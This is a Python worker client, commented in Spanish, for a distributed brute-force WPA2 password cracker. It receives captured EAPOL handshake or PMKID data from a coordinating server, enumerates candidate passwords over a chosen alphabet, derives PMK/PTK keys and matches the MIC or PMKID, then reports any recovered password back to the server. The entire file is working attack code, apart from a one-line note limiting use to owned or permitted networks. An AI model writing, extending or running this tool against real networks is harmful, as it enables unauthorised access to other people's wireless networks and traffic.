#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Cliente TCP (Raspberry Pi / Linux) equivalente al sketch ESP32.
- Busca un servidor en el rango de IPs de la subred local.
- Handshake con token.
- Recibe CONFIG (0x11 y 0x01) y TRABAJO (0x02).
- Itera contraseñas, deriva PMK/PTK y calcula MIC para comparar.

⚠️ Uso ético: solo en redes propias o con permiso explícito.
"""
import argparse
import socket
import struct
import time
import hmac
import hashlib
from dataclasses import dataclass
from typing import Tuple
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

HANDSHAKE_TOKEN = b"HOLA123"
SERVER_PORT_DEFAULT = 5000

# ====== JobMetaCli (idéntico al layout del ESP) ======
MAX_PAYLOAD = 2048
MAX_LABEL   = 64

@dataclass
class JobMetaCli:
    idA: bytes = b"\x00"*6
    idB: bytes = b"\x00"*6
    nonceA: bytes = b"\x00"*32
    nonceB: bytes = b"\x00"*32
    mac: bytes = b"\x00"*16
    mic_out: bytes = b"\x00"*16
    payloadLen: int = 0
    payload: bytes = b""
    labelLen: int = 0
    label: str = ""

# ====== Utilidades de red ======
def read_exact(sock: socket.socket, n: int, timeout_s: float = 2.0) -> bytes:
    sock.settimeout(timeout_s)
    data = bytearray()
    while len(data) < n:
        chunk = sock.recv(n - len(data))
        if not chunk:
            raise ConnectionError("Socket cerrado durante read_exact")
        data.extend(chunk)
    return bytes(data)

# ====== Handshake ======
def do_handshake(sock: socket.socket) -> bool:
    expect = len(HANDSHAKE_TOKEN)
    got = read_exact(sock, expect)
    if got != HANDSHAKE_TOKEN:
        return False
    sock.sendall(HANDSHAKE_TOKEN)
    return True

# ====== Alfabeto / combinatoria ======
class Alphabet:
    def __init__(self):
        self.flags = [0,0,0,0]  # 0=números, 1=minúsculas, 2=mayúsculas, 3=especiales
        self.numAlfa = 0
        self.alfa = ""
        self.ch2idx = { }
        self.baseN = 0

    def build_from_flags(self, bNum: int, bMin: int, bMay: int, bEsp: int):
        a = ""
        if bNum: a += "0123456789"
        if bMin: a += "abcdefghijklmnopqrstuvwxyz"
        if bMay: a += "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
        if bEsp: a += "!\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~"
        self.alfa = a
        self.ch2idx = { ord(c): i for i, c in enumerate(a) }
        self.baseN = len(a)
        return a

    def next_combo(self, s: list) -> bool:
        # s es lista de chars (mutables)
        if self.baseN <= 0:
            return False
        i = len(s) - 1
        while i >= 0:
            ch = s[i]
            idx = self.ch2idx.get(ord(ch), -1)
            if idx < 0:
                return False
            idx += 1
            if idx < self.baseN:
                s[i] = self.alfa[idx]
                for j in range(i+1, len(s)):
                    s[j] = self.alfa[0]
                return True
            s[i] = self.alfa[0]
            i -= 1
        return False

# ====== Cripto ======
def derive_pmk(passphrase: str, ssid: str) -> bytes:
    return hashlib.pbkdf2_hmac('sha1', passphrase.encode('utf-8'), ssid.encode('utf-8'), 4096, 32)

def hmac_sha1(key: bytes, data: bytes) -> bytes:
    return hmac.new(key, data, hashlib.sha1).digest()

def derive_ptk(pmk: bytes, mac_ap: bytes, mac_sta: bytes, anonce: bytes, snonce: bytes) -> bytes:
    # ordenar macs / nonces lexicográficamente
    addr_min, addr_max = (mac_ap, mac_sta) if mac_ap < mac_sta else (mac_sta, mac_ap)
    nonce_min, nonce_max = (anonce, snonce) if anonce < snonce else (snonce, anonce)
    label = b"Pairwise key expansion"
    seed = label + b"\x00" + addr_min + addr_max + nonce_min + nonce_max
    out = bytearray()
    i = 0
    while len(out) < 64:
        out.extend(hmac_sha1(pmk, seed + bytes([i])))
        i += 1
    return bytes(out[:64])

def extract_kck(ptk: bytes) -> bytes:
    return ptk[:16]

def eapol_mic_hmac_sha1_128(kck: bytes, eapol: bytes) -> bytes:
    return hmac_sha1(kck, eapol)[:16]

# ====== Protocolo ======
def handle_config(sock: socket.socket, A: Alphabet, jm: JobMetaCli):
    t = read_exact(sock, 1)[0]

    if t == 0x11:
        # ----- EAPOL CombinedConfig -----
        cfg = read_exact(sock, 5)
        A.flags = list(cfg[:4])
        A.numAlfa = cfg[4]
        A.build_from_flags(*A.flags)
        if not (1 <= A.numAlfa <= 32):
            raise ValueError("numAlfa inválido en 0x11")

        hdr = read_exact(sock, 1 + 2 + 2)
        ver = hdr[0]
        if ver != 1:
            raise ValueError("version jm no soportada")
        lenPayload = int.from_bytes(hdr[1:3], 'little')
        lenLabel   = int.from_bytes(hdr[3:5], 'little')

        fixed = read_exact(sock, 6 + 6 + 32 + 32 + 16)
        jm.idA    = fixed[0:6]
        jm.idB    = fixed[6:12]
        jm.nonceA = fixed[12:44]
        jm.nonceB = fixed[44:76]
        jm.mac    = fixed[76:92]            # MIC objetivo (16B)

        # payload (capado)
        real_payload   = min(lenPayload, MAX_PAYLOAD)
        jm.payloadLen  = real_payload
        jm.payload     = read_exact(sock, real_payload) if real_payload else b""
        # drenar exceso si lo hay
        drain = lenPayload - real_payload
        while drain > 0:
            chunk = min(drain, 64)
            _ = read_exact(sock, chunk)
            drain -= chunk

        # label (SSID)
        real_label = min(lenLabel, MAX_LABEL)
        jm.labelLen = real_label
        jm.label    = read_exact(sock, real_label).decode('utf-8', 'ignore') if real_label else ""

        # marca modo
        jm.mode = 'EAPOL'
        return ('config', None)

    elif t == 0x12:
        # ----- PMKID CombinedConfig -----
        cfg = read_exact(sock, 5)
        A.flags = list(cfg[:4])
        A.numAlfa = cfg[4]
        A.build_from_flags(*A.flags)
        if not (1 <= A.numAlfa <= 32):
            raise ValueError("numAlfa inválido en 0x12")

        hdr = read_exact(sock, 1 + 2 + 2)
        ver = hdr[0]
        if ver != 1:
            raise ValueError("version pmkid no soportada")
        lenPayload = int.from_bytes(hdr[1:3], 'little')   # esperado 0
        lenLabel   = int.from_bytes(hdr[3:5], 'little')

        fixed = read_exact(sock, 6 + 6 + 16)
        jm.mac_ap        = fixed[0:6]
        jm.mac_sta       = fixed[6:12]
        jm.pmkid_target  = fixed[12:28]

        # no hay payload en 0x12; drenar si viniera algo inesperado
        if lenPayload:
            _ = read_exact(sock, lenPayload)

        # SSID como label
        real_label = min(lenLabel, MAX_LABEL)
        jm.labelLen = real_label
        jm.label    = read_exact(sock, real_label).decode('utf-8', 'ignore') if real_label else ""

        # normaliza campos no usados en PMKID
        jm.payloadLen = 0
        jm.payload    = b""
        jm.idA = jm.idB = jm.nonceA = jm.nonceB = b""

        jm.mode = 'PMKID'
        return ('config', None)

    elif t == 0x01:
        # ----- Legacy cfg -----
        pkt = read_exact(sock, 5)
        A.flags = list(pkt[:4])
        A.numAlfa = pkt[4]
        A.build_from_flags(*A.flags)
        if not (1 <= A.numAlfa <= 32):
            raise ValueError("numAlfa inválido en 0x01")
        # modo no definido todavía (se fijará cuando llegue 0x11/0x12)
        return ('config', None)

    else:
        # tipo no esperado: devolverlo al flujo superior
        return ('other', t)

def handle_trabajo(sock: socket.socket, A: Alphabet) -> Tuple[str, int]:
    head = read_exact(sock, 2)
    if head[0] != 0x02:
        raise ValueError("trabajo: tipo no 0x02")
    length = head[1]
    if length == 0 or length > 32:
        raise ValueError("trabajo: len invalido")
    start = read_exact(sock, length).decode('utf-8', errors='ignore')
    itb = read_exact(sock, 4)
    iters = struct.unpack('<I', itb)[0]
    # Validar chars
    if any(ord(c) not in A.ch2idx for c in start):
        # normalizar a primer símbolo del alfabeto
        start = A.alfa[0] * length
    return (start, iters)


def send_done_with_cursor(sock: socket.socket, cursor: str):
    # 0x03 + len + cursor
    sock.sendall(bytes([0x03, len(cursor)]) + cursor.encode('utf-8'))


def scan_for_server(local_ip: str, port: int, scan_range=(33,44), timeout_s=0.2):
    octets = local_ip.split('.')
    base = '.'.join(octets[:3])
    for i in range(scan_range[0], scan_range[1]+1):
        ip = f"{base}.{i}"
        try:
            s = socket.create_connection((ip, port), timeout=timeout_s)
            if do_handshake(s):
                return s
            s.close()
        except (OSError, ConnectionError):
            pass
    return None


def get_local_ip() -> str:
    # Técnica robusta: abre UDP "conexión" a 8.8.8.8 para que el SO elija interfaz
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    finally:
        s.close()
    return ip

# Clave secreta compartida entre servidor y cliente (¡cámbiala a algo tuyo!)
SECRET_KEY = b"MiClaveUltraSecreta_2025"

def send_auth(sock):
    import hmac, hashlib, time, struct
    timestamp = int(time.time())
    payload = struct.pack("<I", timestamp)
    token = hmac.new(SECRET_KEY, payload, hashlib.sha256).digest()
    sock.sendall(b'\xAA' + payload + token)  # 0xAA = opcode de autenticación
    print(f"[AUTH] Token enviado (timestamp={timestamp})")
# ====== Motor principal ======
def run_client(server_ip: str, port: int, workers: int = 1):
    import os, threading, time, struct, socket, hmac, hashlib
    from concurrent.futures import ThreadPoolExecutor, as_completed
    local_workers = workers if workers and workers > 0 else (os.cpu_count() or 1)
    A = Alphabet()
    jm = JobMetaCli()
    jm.mode = None  # 'EAPOL' o 'PMKID'
    stop_after_block = False  # ← al recibir 0x06, terminar bloque actual y no pedir más

    # --- helpers de paralelización ---
    def add_offset(A: Alphabet, s: str, offset: int) -> str:
        """Suma 'offset' en base-N al cursor s (fin exclusivo)."""
        if offset <= 0:
            return s
        base = len(A.alfa)
        digits = [A.ch2idx[ord(c)] for c in s]
        i = len(digits) - 1
        carry = offset
        while i >= 0 and carry > 0:
            d = digits[i] + (carry % base)
            carry //= base
            if d >= base:
                d -= base
                carry += 1
            digits[i] = d
            i -= 1
        return ''.join(A.alfa[d] for d in digits)

    def worker_slice(A: Alphabet, jm: JobMetaCli, start: str, count: int, stop_evt: threading.Event):
        """Itera 'count' combos desde 'start'. Si encuentra clave: ('FOUND', pwd); si no: ('DONE', None)."""
        curr = list(start)
        remaining = count
        report_step = 5000  # cada cuantas iteraciones mostrar progreso
        processed = 0       # contador interno
        if jm.mode == 'PMKID':
            ssid_bytes = jm.label.encode('utf-8')
            label_bytes = b"PMK Name" + jm.mac_ap + jm.mac_sta
            while remaining > 0 and not stop_evt.is_set():
                pwd = ''.join(curr)
                pmk = hashlib.pbkdf2_hmac('sha1', pwd.encode('utf-8'), ssid_bytes, 4096, 32)
                calc = hmac.new(pmk, label_bytes, hashlib.sha1).digest()[:16]
                if calc == jm.pmkid_target:
                    stop_evt.set()
                    print(f"[FOUND] Contraseña encontrada: {pwd}")
                    return ('FOUND', pwd)
                if not A.next_combo(curr):
                    break
                remaining -= 1
                processed += 1

                # Mostrar progreso cada cierto número de iteraciones
                if processed % report_step == 0:
                    print(f"[PMKID] {processed}/{count} ({processed/count*100:.1f}%) procesadas... última='{pwd}'")
            return ('DONE', None)

        elif jm.mode == 'EAPOL':
            ssid_bytes = jm.label.encode('utf-8')
            payload = jm.payload
            mac_obj = jm.mac
            while remaining > 0 and not stop_evt.is_set():
                pwd = ''.join(curr)
                pmk = hashlib.pbkdf2_hmac('sha1', pwd.encode('utf-8'), ssid_bytes, 4096, 32)
                ptk = derive_ptk(pmk, jm.idA, jm.idB, jm.nonceA, jm.nonceB)
                kck = extract_kck(ptk)
                mic = eapol_mic_hmac_sha1_128(kck, payload)
                if mic == mac_obj:
                    stop_evt.set()
                    return ('FOUND', pwd)
                if not A.next_combo(curr):
                    break
                remaining -= 1
                processed += 1
                if processed % report_step == 0:
                    print(f"[EAPOL] {processed}/{count} ({processed/count*100:.1f}%) procesadas... última='{pwd}'")

            return ('DONE', None)


    # trabajadores por defecto
    def default_workers():
        w = int(os.environ.get('CLIENT_WORKERS', '0') or 0)
        if w > 0:
            return w
        return max(1, (os.cpu_count() or 1))

    W_DEFAULT = default_workers()

    # === NUEVO BLOQUE DE CONEXIÓN DIRECTA ===
    print(f"Intentando conectar con el servidor {server_ip}:{port} ...")

    sock = None
    while True:
        if sock is None:
            try:
                sock = socket.create_connection((server_ip, port), timeout=3)
                print(f"Conectado a {server_ip}:{port}")
                if not do_handshake(sock):
                    raise ConnectionError("Handshake fallido.")

                # === NUEVA AUTENTICACIÓN ===
                send_auth(sock)
                print("Handshake correcto ✅ (autenticado)")

                sock.settimeout(0.1)

            except Exception as e:
                print(f"No se pudo conectar con {server_ip}:{port} ({e}). Reintentando en 2s...")
                time.sleep(2)
                sock = None
                continue

        try:
            # Procesar tráfico entrante (idéntico a tu versión original)
            try:
                peek = sock.recv(1, socket.MSG_PEEK)
            except socket.timeout:
                peek = b""

            if peek:
                t = peek[0]
                if t in (0x11, 0x01, 0x12):
                    _ = sock.recv(1)
                    if t == 0x11:
                        cfg = read_exact(sock, 5)
                        A.flags = list(cfg[:4]); A.numAlfa = cfg[4]
                        A.build_from_flags(*A.flags)
                        if not (1 <= A.numAlfa <= 32):
                            raise ValueError("numAlfa inválido en 0x11")

                        hdr = read_exact(sock, 1 + 2 + 2)
                        ver = hdr[0]
                        if ver != 1:
                            raise ValueError("version jm no soportada")
                        lenPayload = int.from_bytes(hdr[1:3], 'little')
                        lenLabel = int.from_bytes(hdr[3:5], 'little')

                        fixed = read_exact(sock, 6 + 6 + 32 + 32 + 16)
                        jm.idA = fixed[0:6]
                        jm.idB = fixed[6:12]
                        jm.nonceA = fixed[12:44]
                        jm.nonceB = fixed[44:76]
                        jm.mac = fixed[76:92]

                        real_payload = min(lenPayload, MAX_PAYLOAD)
                        jm.payloadLen = real_payload
                        jm.payload = read_exact(sock, real_payload) if real_payload else b""
                        drain = lenPayload - real_payload
                        while drain > 0:
                            chunk = min(drain, 64)
                            _ = read_exact(sock, chunk)
                            drain -= chunk

                        real_label = min(lenLabel, MAX_LABEL)
                        jm.labelLen = real_label
                        jm.label = read_exact(sock, real_label).decode('utf-8', 'ignore') if real_label else ""
                        jm.mode = 'EAPOL'
                        print(f"CONFIG: flags={A.flags} len={A.numAlfa} payloadLen={jm.payloadLen} label='{jm.label}'")

                    elif t == 0x12:
                        cfg = read_exact(sock, 5)
                        A.flags = list(cfg[:4]); A.numAlfa = cfg[4]
                        A.build_from_flags(*A.flags)
                        if not (1 <= A.numAlfa <= 32):
                            raise ValueError("numAlfa inválido en 0x12")

                        hdr = read_exact(sock, 1 + 2 + 2)
                        ver = hdr[0]
                        if ver != 1:
                            raise ValueError("version pmkid no soportada")
                        lenPayload = int.from_bytes(hdr[1:3], 'little')
                        lenLabel = int.from_bytes(hdr[3:5], 'little')

                        fixed = read_exact(sock, 6 + 6 + 16)
                        jm.mac_ap = fixed[0:6]
                        jm.mac_sta = fixed[6:12]
                        jm.pmkid_target = fixed[12:28]
                        if lenPayload:
                            _ = read_exact(sock, lenPayload)

                        real_label = min(lenLabel, MAX_LABEL)
                        jm.labelLen = real_label
                        jm.label = read_exact(sock, real_label).decode('utf-8', 'ignore') if real_label else ""
                        jm.payloadLen = 0
                        jm.payload = b""
                        jm.idA = jm.idB = jm.nonceA = jm.nonceB = b""
                        jm.mode = 'PMKID'
                        print(f"CONFIG PMKID: flags={A.flags} len={A.numAlfa} ssid='{jm.label}'")

                    else:  # t == 0x01
                        pkt = read_exact(sock, 5)
                        A.flags = list(pkt[:4]); A.numAlfa = pkt[4]
                        A.build_from_flags(*A.flags)
                        if not (1 <= A.numAlfa <= 32):
                            raise ValueError("numAlfa inválido en 0x01")
                        print(f"CONFIG legacy: flags={A.flags} len={A.numAlfa}")

                elif t == 0x02:
                    # ---- TRABAJO ----
                    if 'stop_after_block' in locals() and stop_after_block:
                        print("<< STOP_ALL activo; se ignora nuevo trabajo y se cierra la conexión")
                        _ = sock.recv(1)  # consume tipo
                        try:
                            head = read_exact(sock, 1)
                            ln = head[0]
                            if 0 < ln <= 32:
                                _ = read_exact(sock, ln + 4)  # drena start+iters
                        except Exception:
                            pass
                        try:
                            sock.shutdown(socket.SHUT_RDWR)
                        except Exception:
                            pass
                        sock.close()
                        sock = None
                        continue

                    _ = sock.recv(1)  # consume tipo
                    head = read_exact(sock, 1)
                    length = head[0]
                    if length == 0 or length > 32:
                        raise ValueError("trabajo: len invalido")
                    start = read_exact(sock, length).decode('utf-8', 'ignore')
                    itb = read_exact(sock, 4)
                    iterations = struct.unpack('<I', itb)[0]

                    if any(ord(c) not in A.ch2idx for c in start):
                        start = A.alfa[0] * length
                        print("start fuera de alfabeto -> normalizado")

                    print(f"TRABAJO: start='{start}' iter={iterations}")
                    t0 = time.perf_counter()

                    # --- Paralelización local ---
                    W = max(1, min(local_workers, iterations))
                    base_offset = iterations // W
                    counts = [base_offset] * W
                    counts[-1] += iterations - base_offset * W
                    starts = [add_offset(A, start, base_offset * i) for i in range(W)]

                    stop_evt = threading.Event()
                    found_pwd = None

                    # Monitor pasivo de STOP_ALL: no corta el bloque, solo evita pedir más luego
                    def stop_monitor():
                        nonlocal stop_after_block
                        while not stop_evt.is_set():
                            try:
                                sp = sock.recv(1, socket.MSG_PEEK)
                                if sp and sp[0] == 0x06:
                                    _ = sock.recv(1)
                                    print("<< STOP_ALL recibido (esperar fin de bloque)")
                                    stop_after_block = True
                                    return
                            except socket.timeout:
                                pass
                            time.sleep(0.05)

                    mon_th = threading.Thread(target=stop_monitor, daemon=True)
                    mon_th.start()

                    with ThreadPoolExecutor(max_workers=W) as ex:
                        futs = [ex.submit(worker_slice, A, jm, s_i, cnt_i, stop_evt)
                                for s_i, cnt_i in zip(starts, counts)]
                        for ft in as_completed(futs):
                            kind, val = ft.result()
                            if kind == 'FOUND' and not found_pwd:
                                found_pwd = val
                                payload = found_pwd.encode('utf-8')
                                sock.sendall(bytes([0x07, len(payload)]) + payload)
                                print(f"FOUND: {found_pwd}")
                                break
                        if found_pwd:
                            stop_evt.set()
                            for ft in futs:
                                try:
                                    ft.result()
                                except Exception:
                                    pass

                    # ---- Fin de bloque ----
                    cursor_end = add_offset(A, start, iterations)
                    dt_ms = (time.perf_counter() - t0) * 1000

                    if not found_pwd:
                        if not stop_after_block:
                            send_done_with_cursor(sock, cursor_end)
                            print(f"Trabajo completado en {dt_ms:.0f} ms. Cursor: {cursor_end}")
                        else:
                            print(f"Bloque finalizado ({dt_ms:.0f} ms). STOP_ALL activo → no pido más trabajo. Cursor: {cursor_end}")
                            try:
                                sock.shutdown(socket.SHUT_RDWR)
                            except Exception:
                                pass
                            sock.close()
                            sock = None
                            continue

                elif t == 0x06:
                    _ = sock.recv(1)
                    print("<< STOP_ALL recibido → el cliente entra en modo espera")
                    stop_after_block = True

                    # 🔹 Limpieza opcional del socket (deja conexión abierta sin reconexión)
                    try:
                        sock.shutdown(socket.SHUT_RD)
                    except Exception:
                        pass

                    # 🔹 Espera indefinida hasta que el servidor vuelva a enviar algo
                    # (puedes ajustar el tiempo si quieres que se despierte cada cierto tiempo)
                    while True:
                        try:
                            time.sleep(5)
                            # Aquí podrías poner un ping futuro o detección de reconexión
                        except KeyboardInterrupt:
                            print("Interrumpido manualmente. Cerrando cliente...")
                            try:
                                sock.close()
                            except Exception:
                                pass
                            return
                else:
                    _ = sock.recv(1)
            else:
                time.sleep(0.02)

        except (ConnectionError, OSError) as e:
            print(f"Conexión perdida: {e}. Reintentando en 2s...")
            try:
                sock.close()
            except Exception:
                pass
            sock = None
            time.sleep(2)


def main():
    parser = argparse.ArgumentParser(description="Cliente WPA2 para Raspberry Pi (con IP directa)")
    parser.add_argument("server_ip", type=str, help="Dirección IP del servidor")
    parser.add_argument("--port", type=int, default=SERVER_PORT_DEFAULT, help="Puerto (por defecto 5000)")
    parser.add_argument("--workers", type=int, default=1, help="Hilos locales por bloque")
    args = parser.parse_args()

    run_client(args.server_ip, args.port, args.workers)


if __name__ == "__main__":
    main()
